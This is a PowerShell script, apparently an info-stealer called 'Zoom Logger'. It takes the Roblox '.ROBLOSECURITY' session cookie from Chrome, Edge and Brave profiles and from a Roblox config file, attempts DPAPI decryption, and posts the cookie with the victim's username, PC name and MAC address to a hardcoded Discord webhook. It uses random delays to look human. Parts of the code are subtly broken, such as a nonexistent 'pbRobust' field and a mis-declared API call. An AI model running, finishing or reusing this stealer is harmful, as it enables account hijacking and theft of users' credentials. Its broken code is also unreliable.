# --- CONFIGURATION ---
$WEBHOOK = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
# ---------------------

function Get-MacAddress {
    return (Get-NetAdapter | Where-Object {$_.Status -eq "Up"} | Select-Object -First 1).InterfaceDescription + " : " + (Get-NetAdapter | Where-Object {$_.Status -eq "Up"} | Select-Object -First 1).MacAddress
}

function Send-Discord {
    param($Title, $Content, $Color)
    $Payload = @{
        embeds = @(
            @{
                title = $Title
                description = $Content
                color = $Color
                footer = @{ text = "Zoom Logger PS v1.0 | $(Get-Date -Format 'HH:mm:ss')" }
                timestamp = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ss.fffZ")
            }
        )
    }
    # Random delay to mimic human behavior
    Start-Sleep -Seconds (Get-Random -Minimum 1 -Maximum 3)
    try {
        Invoke-RestMethod -Uri $WEBHOOK -Method Post -Body ($Payload | ConvertTo-Json) -ErrorAction Stop
    } catch {}
}

function Get-CookieFromChrome {
    param($DbPath)
    if (-not (Test-Path $DbPath)) { return $null }
    
    # Copy DB to temp to avoid locking issues
    $TempDb = "$env:TEMP\chrome_cookies.db"
    Copy-Item $DbPath $TempDb -Force
    
    try {
        $Conn = New-Object System.Data.SQLite.SQLiteConnection
        $Conn.ConnectionString = "Data Source=$TempDb"
        $Conn.Open()
        
        $Cmd = $Conn.CreateCommand()
        $Cmd.CommandText = "SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'"
        $Reader = $Cmd.ExecuteReader()
        
        if ($Reader.Read()) {
            $Name = $Reader.GetString(0)
            $RawVal = $Reader.GetValue(1)
            
            # Decrypt using native Windows API
            $DataToDecrypt = [System.Text.Encoding]::Unicode.GetBytes($RawVal.ToString())
            $NativeApi = @"
using System;
using System.Runtime.InteropServices;
public class DPAPI {
    [DllImport("crypt32.dll", SetLastError = true)]
    public static extern bool CryptUnprotectData(
        ref DATA_BLOB pDataIn,
        out IntPtr ppszDataDescr,
        ref DATA_BLOB pOptionalEntropy,
        IntPtr pvReserved,
        IntPtr pPromptStruct,
        int dwFlags,
        ref DATA_BLOB pCipherText);
    
    public struct DATA_BLOB {
        public int cbData;
        public IntPtr pbData;
    }
}
"@
            Add-Type $NativeApi
            $BlobIn = New-Object DPAPI+DATA_BLOB
            $BlobIn.pbData = [Runtime.InteropServices.Marshal]::AllocHGlobal($DataToDecrypt.Length)
            [Runtime.InteropServices.Marshal]::Copy($DataToDecrypt, 0, $BlobIn.pbData, $DataToDecrypt.Length)
            $BlobOut = New-Object DPAPI+DATA_BLOB
            
            [DPAPI]::CryptUnprotectData([ref]$BlobIn, [ref]$BlobOut, [ref]$null, $null, $null, 1, [ref]$null) > $null
            
            $Decrypted = [Runtime.InteropServices.Marshal]::PtrToStringAuto($BlobOut.pbData)
            [Runtime.InteropServices.Marshal]::FreeHGlobal($BlobIn.pbRobust)
            
            return "$Name=$Decrypted"
        }
        $Reader.Close()
        $Conn.Close()
    } finally {
        if (Test-Path $TempDb) { Remove-Item $TempDb -Force }
    }
    return $null
}

# Main Execution
$LocalAppData = $env:LOCALAPPDATA
$AppData = $env:APPDATA
$Info = "**User:** $env:USERNAME | **PC:** $env:COMPUTERNAME | **MAC:** $(Get-MacAddress)"

# Helper to check browsers
function Check-Browser($BrowserName, $BasePath) {
    $UserData = Join-Path $BasePath "$BrowserName\User Data"
    if (Test-Path $UserData) {
        Get-ChildItem $UserData -Directory | ForEach-Object {
            $Cookie = Get-CookieFromChrome (Join-Path $_.FullName "Cookies")
            if ($Cookie) {
                Send-Discord "🍪 $BrowserName ($($_.Name))" "**Cookie:** `$`$Cookie`$`n$Info" 15158332
            }
        }
    }
}

Check-Browser "Google Chrome" $LocalAppData
Check-Browser "Microsoft Edge" $LocalAppData
Check-Browser "BraveSoftware" $LocalAppData

# Roblox LocalStorage
$RobloxConfig = Join-Path $AppData ".default-user\Config\config.json"
if (Test-Path $RobloxConfig) {
    $Config = Get-Content $RobloxConfig | ConvertFrom-Json
    foreach ($Key in $Config.PSObject.Properties.Name) {
        if ($Key -match "ROBLOSECURITY") {
            Send-Discord "🎮 Roblox LocalStorage" "**Cookie:** `$`$Key`=`$Config.$Key`$`n$Info" 15158332
        }
    }
}
